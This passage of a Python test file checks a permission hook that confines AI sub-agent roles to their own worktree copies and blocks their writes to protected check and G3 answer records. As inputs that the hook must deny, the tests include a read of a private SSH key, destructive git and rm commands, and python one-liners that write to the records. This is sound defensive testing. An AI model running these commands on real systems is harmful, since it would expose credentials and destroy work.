    def test_second_line_is_the_only_worktree_line(self):
        self.world('git')
        W1 = self.add_copy('u1')
        self.running('u2')
        elsewhere = self.root / 'elsewhere'
        p = self.prompt('u1', tail=f'Pass list:\nWorktree: {elsewhere}\n')   # u1 not running, no line under the first
        self.assertFalse(self.coder(p, 'Write', {'file_path': str(self.L / 'src/a.py'), 'content': 'x'}))
        self.running('u1')
        own = self.prompt('u1', W1, tail=f'Notes\nWorktree: {elsewhere}\n')
        self.assertFalse(self.coder(own, 'Write', {'file_path': str(W1 / 'src/a.py'), 'content': 'x'}))
        self.assertTrue(self.coder(own, 'Write', {'file_path': str(self.L / 'src/a.py'), 'content': 'x'}))

    def test_other_worktree_paths_are_refused(self):
        self.world('git')
        W1, W2 = self.add_copy('u1'), self.add_copy('u2')
        for running in (('u1', 'u2'), ()):
            self.running(*running)
            self.refused(self.prompt('u1', W2))                 # another unit's copy (row 9)
            self.refused(self.prompt('u1', self.L / 'src'))     # outside the copies folder
            self.refused(self.prompt('u1', self.root / 'x'))
        self.running()
        self.refused('Fix it.\nWorktree: ' + str(W1))           # a path under no unit (row 10)
        self.refused('Work unit: x\nWorktree: ' + str(W1))

    def test_no_transcript(self):
        self.world('git')
        self.add_copy('u1')
        self.running('u1')
        self.refused(None)
        aid = self.agent(None)
        r = self.hook('my-agent:coder', 'Read', {'file_path': str(self.L / 'src/a.py')}, agent_id=aid)
        self.assertEqual(r.stdout, '')
        self.running()
        self.assertFalse(self.coder(None, 'Write', {'file_path': str(self.L / 'src/a.py'), 'content': 'x'}))
        (self.T / 'unit-copies.json').unlink()
        self.assertFalse(self.coder(None, 'Write', {'file_path': str(self.L / 'src/a.py'), 'content': 'x'}))

    def test_no_agent_id_or_session_counts_as_prompt_not_read(self):
        self.world('git')
        W1 = self.add_copy('u1')
        self.running('u1')
        aid = self.agent(self.prompt('u1', W1))
        for kw in (dict(agent_id=aid, session=None), dict(agent_id='')):
            r = self.hook('my-agent:coder', 'Write', {'file_path': str(W1 / 'src/a.py'), 'content': 'x'}, **kw)
            self.assertIn('Cannot tell', json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'])

    def test_rules_without_session_id_or_agent_id(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location('scope_guard_under_test', L4 / 'hooks' / 'scope-guard.py')
        guard = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(guard)
        L, T, _ = self.world('git')
        active = ma_active.find_active(str(L))
        with mock.patch.dict(os.environ, dict(MA_DATA_DIR=str(self.root / 'agent-tasks'))):
            self.assertEqual(guard.rules('coder', active, L).write, [L])
            self.running('u1')
            self.assertEqual(guard.rules('coder', active, L).write, [])
            (T / 'unit-copies.json').write_text('{not json')
            self.assertEqual(guard.rules('coder', active, L).write, [])
            (T / 'unit-copies.json').write_text('[]')   # not the state file's shape: fail closed too
            self.assertEqual(guard.rules('coder', active, L, None, None).write, [])
            (T / 'unit-copies.json').unlink()
            self.assertEqual(guard.rules('coder', active, L, None, None).write, [L])

    def test_hook_call_from_inside_a_copy(self):
        for kind in ('nongit', 'git'):
            with self.subTest(kind=kind):
                L, T, _ = self.world(kind)
                W1 = self.add_copy('u1')
                self.running('u1')
                p = self.prompt('u1', W1)
                for cwd in (L, W1, W1 / 'src'):
                    self.assertFalse(self.coder(p, 'Write', {'file_path': str(W1 / 'src/a.py'), 'content': 'x'}, cwd=cwd))
                    self.assertTrue(self.coder(p, 'Write', {'file_path': str(L / 'src/a.py'), 'content': 'x'}, cwd=cwd))

    ALLOWED = ('git -C {W} status', 'git -C {W} diff', 'cd {W} && git log -3', 'git -C {W} stash list',
               'cd {W} && git branch', 'git -C {W} tag', 'git -C {W} config --get core.bare', 'git -C {W} worktree list',
               'git -C {W} remote -v')
    DENIED = ('cd {W} && git add -A', 'git -C {W} add -A', 'git --git-dir {S} add -A', 'cd {W} && git mv a b',
              "sh -c 'cd {W} && git mv a b'", 'cd {W} && git branch --set-upstream-to=x', 'cd {W} && git config --edit',
              'cd {W} && git config -e', 'git --git-dir={S} --work-tree={L} status', 'GIT_DIR={S} git status')

    def test_git_commands_of_a_copy_coder(self):
        for kind in ('git', 'nongit', 'linked'):
            with self.subTest(kind=kind):
                L, T, common = self.world(kind)
                W1 = self.add_copy('u1')
                self.running('u1')
                p = self.prompt('u1', W1)
                fill = dict(W=W1, S=common, L=L)
                for cmd in self.ALLOWED:
                    self.assertFalse(self.coder(p, 'Bash', {'command': cmd.format(**fill)}, cwd=W1), cmd)
                for cmd in self.DENIED:
                    self.assertTrue(self.coder(p, 'Bash', {'command': cmd.format(**fill)}, cwd=W1), cmd)

    def test_git_mv_stays_allowed_for_main_tree_and_f19_coders(self):
        L, T, _ = self.world('git')
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': 'git mv src/a src/b'}))
        self.running('u2')
        self.assertFalse(self.coder('Work unit: u3\n', 'Bash', {'command': 'git mv src/a src/b'}))
        (L / '.git' / 'worktrees' / 'agent-x').mkdir(parents=True)
        W = L / '.claude' / 'worktrees' / 'agent-x'
        (W / 'src').mkdir(parents=True)
        (W / '.git').write_text(f"gitdir: {L / '.git' / 'worktrees' / 'agent-x'}\n")
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': 'git mv src/a src/b'}, cwd=W))
        self.assertFalse(self.denied('my-agent:coder', 'Write', {'file_path': str(W / 'src/a.py')}, cwd=W))

    def real_git(self, args, cwd, **kw):
        env = dict(os.environ, GIT_CONFIG_GLOBAL='/dev/null', GIT_CONFIG_NOSYSTEM='1', GIT_AUTHOR_NAME='t',
                   GIT_AUTHOR_EMAIL='t@t', GIT_COMMITTER_NAME='t', GIT_COMMITTER_EMAIL='t@t')
        return subprocess.run(args, cwd=cwd, env=env, capture_output=True, text=True, **kw)

    def snapshot(self, gitdir, skip):
        out = {}
        for p in sorted(Path(gitdir).rglob('*')):
            if p.is_file() and p != skip:
                out[str(p.relative_to(gitdir))] = (p.stat().st_size, p.read_bytes())
        return out

    def test_read_commands_write_nothing_in_the_git_dir_but_the_copy_index(self):
        """Settles the To confirm item: what git writes when the allowed read forms run in a copy."""
        if shutil.which('git') is None:
            self.skipTest('no git program')
        forms = ['status', 'diff', 'log -3', 'stash list', 'stash show', 'branch', 'branch -a', 'branch -v',
                 'branch --show-current', 'tag', 'tag -l', 'config --get core.bare', 'config --get-all core.bare',
                 'config --list', 'worktree list', 'worktree list --porcelain', 'remote', 'remote -v', 'show HEAD',
                 'blame f.txt', 'annotate f.txt', 'ls-files', 'ls-tree HEAD', 'rev-parse HEAD', 'grep x',
                 'cat-file -p HEAD', 'describe --always', 'shortlog -s HEAD', 'rev-list HEAD', 'merge-base HEAD HEAD',
                 'name-rev HEAD', 'show-ref', 'for-each-ref', 'count-objects', 'check-ignore -q f.txt',
                 'whatchanged', 'var GIT_AUTHOR_IDENT', 'help', 'version']
        for kind in ('nongit', 'git'):
            with self.subTest(kind=kind):
                L = self.root / f'real-{kind}'
                T = make_task(L, task=TASK, git=False)
                (L / 'f.txt').write_text('x\n')
                if kind == 'git':
                    gitdir, base = L / '.git', ['git']
                    self.real_git(['git', 'init', '-q'], L)
                else:
                    gitdir = T / 'copy-store'
                    base = ['git', f'--git-dir={gitdir}', f'--work-tree={L}']
                    self.real_git(['git', 'init', '-q', '--bare', str(gitdir)], L)
                self.real_git(base + ['add', 'f.txt'], L)
                self.real_git(base + ['commit', '-q', '-m', 'base'], L)
                W = self.copy_path('u1', L)
                r = self.real_git(base + ['worktree', 'add', '-q', '--detach', str(W)], L)
                self.assertEqual(r.returncode, 0, r.stderr)
                (W / 'f.txt').write_text('y\n')
                self.real_git(['git', 'stash', '-q'], W)
                (W / 'f.txt').write_text('z\n')
                (T / 'unit-copies.json').write_text(json.dumps({'running': ['u1'], 'created': []}))
                self.L, self.T = L, T
                p = self.prompt('u1', W)
                index = gitdir / 'worktrees' / W.name / 'index'
                before = self.snapshot(gitdir, index)
                for form in forms:
                    for cmd in (f'cd {W} && git {form}', f'git -C {W} {form}'):
                        with self.subTest(cmd=cmd):
                            self.assertFalse(self.coder(p, 'Bash', {'command': cmd}, cwd=W), cmd)
                            self.real_git(['sh', '-c', cmd], L, timeout=30)
                            after = self.snapshot(gitdir, index)
                            changed = sorted(k for k in set(before) | set(after) if before.get(k) != after.get(k))
                            self.assertEqual(changed, [], f'{cmd}: git wrote {changed} in {gitdir}')


class RecordDenyTest(unittest.TestCase):
    """No role writes the check record `T/checks.md` or `T/checks/` (docs/specs/my-agent/gates-guards.md, "Record deny")."""
    setUp, tearDown = ScopeGuardTest.setUp, ScopeGuardTest.tearDown
    hook, denied, guard_lines = ScopeGuardTest.hook, ScopeGuardTest.denied, ScopeGuardTest.guard_lines

    def reason_for(self):
        return 'scope-guard: ' + ('Only check-commands.py writes checks.md and checks/ (task %s); run python3 '
                                  '"${CLAUDE_PLUGIN_ROOT}/l4-tools-guards/scripts/check-commands.py" --task "%s"'
                                  % (TASK, self.T))

    def assertRecordDeny(self, r):
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'], self.reason_for())

    def test_deny_text_is_the_shared_one(self):
        import ma_schema
        self.assertEqual(ma_schema.RECORD_DENY.format(task=TASK, folder=self.T), self.reason_for()[len('scope-guard: '):])
        self.assertNotIn('RECORD_DENY =', (L4 / 'hooks' / 'scope-guard.py').read_text(encoding='utf-8'))
        self.assertIn('ma_schema.RECORD_DENY', (L4 / 'hooks' / 'scope-guard.py').read_text(encoding='utf-8'))

    def test_every_role_is_denied_a_write_of_the_record(self):
        for role in ('coder', 'writer', 'researcher', 'verifier', 'reviewer'):
            with self.subTest(role=role):
                self.assertRecordDeny(self.hook(f'my-agent:{role}', 'Write',
                                                {'file_path': str(self.T / 'checks.md'), 'content': 'x'}))

    def test_writer_bash_and_researcher_write_into_logs_are_denied(self):
        self.assertRecordDeny(self.hook('my-agent:writer', 'Bash', {'command': f'cp x {self.T}/checks/02.log'}))
        self.assertRecordDeny(self.hook('my-agent:researcher', 'Write',
                                        {'file_path': str(self.T / 'checks' / '01.log'), 'content': 'x'}))
        self.assertRecordDeny(self.hook('my-agent:coder', 'Bash',
                                        {'command': f'python3 -c "open(\'{self.T}/checks.md\',\'w\')"'}))
        self.assertEqual(len(self.guard_lines()), 3)

    def test_writer_work_folder_is_still_allowed(self):
        self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(self.T / 'work' / 'a.md'),
                                                                 'content': 'x'}))
        self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(self.T / 'work' / 'checks.md'),
                                                                 'content': 'x'}))

    def test_codex_patch_for_a_subagent_is_denied(self):
        make_task(self.L, task=TASK, session='019a0000-0000-7000-8000-000000000001')
        d = json.loads((Path(__file__).resolve().parent / 'fixtures' / 'codex' /
                        'hook-pre-tool-use-worker-file-change.json').read_text(encoding='utf-8'))
        d['tool_input'] = {'command': f'*** Begin Patch\n*** Add File: {self.T}/checks.md\n+x\n*** End Patch'}
        r = run_hook('scope-guard.py', None, d, self.L, env={'MA_DATA_DIR': str(self.root / 'agent-tasks')})
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn(self.reason_for(), r.stderr)

    def test_antigravity_write_for_a_subagent_is_denied(self):
        make_task(self.L, task=TASK, session='conv-1')
        p = {'hookEventName': 'PreToolUse', 'conversationId': 'conv-1', 'cwd': str(self.L),
             'agentType': 'my-agent-coder', 'agentId': 'sub-1',
             'toolCall': {'id': 't1', 'name': 'write_file', 'args': {'Path': str(self.T / 'checks.md'), 'Content': 'x'}}}
        r = run_hook('scope-guard.py', None, p, self.L, env={'MA_DATA_DIR': str(self.root / 'agent-tasks')})
        self.assertEqual(r.returncode, 0, r.stderr)
        out = json.loads(r.stdout)
        self.assertEqual((out['decision'], out['reason']), ('deny', self.reason_for()))


class G3RecordDenyTest(unittest.TestCase):
    """The G3 record `T/g3-answer.json` (docs/specs/my-agent/gates-g3.md, "Record deny for the G3 answer"; Q49): no my-agent role writes
    it or runs the hook `g3-answer.py`; a Bash command whose write targets cannot be told is denied while the person's
    G3 answer is unused. The check follows the secret-path check and the check-record deny."""
    setUp, tearDown = ScopeGuardTest.setUp, ScopeGuardTest.tearDown
    hook, denied, guard_lines = ScopeGuardTest.hook, ScopeGuardTest.denied, ScopeGuardTest.guard_lines
    ROLES = ('coder', 'writer', 'researcher', 'verifier', 'reviewer', 'architect', 'explorer')

    @property
    def reason(self):
        return 'scope-guard: ' + ('Only the my-agent G3 hook writes g3-answer.json (task %s); '
                                  'the person\'s G3 answer comes from the popup itself' % TASK)

    @property
    def unknown(self):
        return 'scope-guard: ' + ('While the person\'s G3 answer is unused, a command whose write targets cannot be told is '
                                  'not run (task %s); write it with literal paths, or commit first' % TASK)

    def live(self, **kw):
        import ma_g3
        from test_g3_answer import record
        self.assertTrue(ma_g3.write(self.T, record(**kw)))

    def why(self, agent, tool, ti):
        r = self.hook(agent, tool, ti)
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'] if r.stdout else None

    def test_every_role_is_denied_a_write_of_the_record(self):
        R = self.T / 'g3-answer.json'
        n = 0
        for role in self.ROLES:
            for tool, ti in (('Write', {'file_path': str(R), 'content': 'x'}), ('Edit', {'file_path': str(R)}),
                             ('Bash', {'command': f'echo x > {R}'}), ('Bash', {'command': f'cp x {R}'}),
                             ('Bash', {'command': f'python3 -c "open(\'{R}\',\'w\')"'})):
                with self.subTest(role=role, tool=tool, ti=ti):
                    n += 1
                    self.assertEqual(self.why(f'my-agent:{role}', tool, ti), self.reason)
                    self.assertEqual(len(self.guard_lines()), n)

    def test_a_run_of_the_writer_is_denied(self):
        W = L4 / 'hooks' / 'g3-answer.py'
        for role in self.ROLES:
            for cmd in (f'python3 {W} post < x.json', f'{W} pre', f"bash -c 'python3 {W} post'",
                        f'python3 -c "import runpy; runpy.run_path(\'{W}\')"'):
                with self.subTest(role=role, cmd=cmd):
                    self.assertEqual(self.why(f'my-agent:{role}', 'Bash', {'command': cmd}), self.reason)

    def test_the_task_folder_files_around_the_record_are_not_affected(self):
        self.assertFalse(self.denied('my-agent:writer', 'Write', {'file_path': str(self.T / 'work' / 'g3-answer.json'), 'content': 'x'}))
        self.assertFalse(self.denied('my-agent:coder', 'Bash', {'command': f'cat {self.T}/g3-answer.json'}))
        self.assertNotEqual(self.why('my-agent:writer', 'Write', {'file_path': str(self.T / 'work' / 'g3-answer.json'),
                                                                 'content': 'x'}), self.reason)

    def test_unknown_targets_are_denied_while_the_answer_is_unused(self):
        self.live()
        for role in ('coder', 'writer'):
            for cmd in ('git checkout -- .', 'git reset --hard', 'xargs rm < list'):
                with self.subTest(role=role, cmd=cmd):
                    self.assertEqual(self.why(f'my-agent:{role}', 'Bash', {'command': cmd}), self.unknown)

    def test_a_copy_from_a_variable_is_denied_while_the_answer_is_unused(self):
        # `ma_bash.write_targets` names the literal destination of `cp $F somewhere`; the G3 check still calls it unknown.
        # (`cp a $D/x` reads a path built from a variable: scope-guard's own "Cannot tell what this command reads" comes first.)
        self.live()
        for role in ('coder', 'writer'):
            for cmd in ('cp $F somewhere', 'cp $F /tmp/x'):
                with self.subTest(role=role, cmd=cmd):
                    self.assertEqual(self.why(f'my-agent:{role}', 'Bash', {'command': cmd}), self.unknown)
            self.assertEqual(self.why(f'my-agent:{role}', 'Bash', {'command': 'cp a $D/x'}), CANNOT_READ)

    def test_no_window_without_a_counted_unused_answer(self):
        import ma_g3
        from test_g3_answer import record
        for name, rec in {'rework': record(answer='Rework'), 'abort': record(answer='Abort'), 'no answer': record(answer=None),
                          'used': record(used={'at': '2026-11-29T10:02:00', 'how': 'allowed'})}.items():
            ma_g3.write(self.T, rec)
            with self.subTest(name=name):
                self.assertNotEqual(self.why('my-agent:coder', 'Bash', {'command': 'cp a $D/x'}), self.unknown)
        (self.T / 'g3-answer.json').unlink()
        self.assertNotEqual(self.why('my-agent:coder', 'Bash', {'command': 'cp a $D/x'}), self.unknown)

    def test_git_add_and_a_commit_are_not_unknown_in_the_window(self):
        self.live()
        for cmd in ('git add a b', "git commit -m 'x' -m 'criteria: 1'", 'git status --porcelain', 'git diff --stat'):
            with self.subTest(cmd=cmd):
                self.assertNotIn(self.why('my-agent:writer', 'Bash', {'command': cmd}), (self.unknown, self.reason))

    def test_a_malformed_record_never_exits_two(self):
        from test_g3_answer import record
        for text in (json.dumps(record(answer=['Commit'])), json.dumps(record(used='yes')), 'nope', '[1]', ''):
            (self.T / 'g3-answer.json').write_text(text, encoding='utf-8')
            for cmd in ('cp a $D/x', "git commit -m 'x'", 'ls src'):
                with self.subTest(text=text, cmd=cmd):
                    r = self.hook('my-agent:coder', 'Bash', {'command': cmd})
                    self.assertEqual(r.returncode, 0, r.stderr)
                    if r.stdout:
                        self.assertNotIn(json.loads(r.stdout)['hookSpecificOutput']['permissionDecisionReason'],
                                         (self.unknown, self.reason))

    def test_the_check_record_deny_comes_first_and_the_secret_check_before_both(self):
        import ma_schema
        self.live()
        self.assertEqual(self.why('my-agent:coder', 'Write', {'file_path': str(self.T / 'checks.md'), 'content': 'x'}),
                         'scope-guard: ' + ma_schema.RECORD_DENY.format(task=TASK, folder=self.T))
        self.assertIn('Secret paths', self.why('my-agent:coder', 'Bash', {'command': 'cat ~/.ssh/id_rsa'}))


if __name__ == '__main__':
    unittest.main()
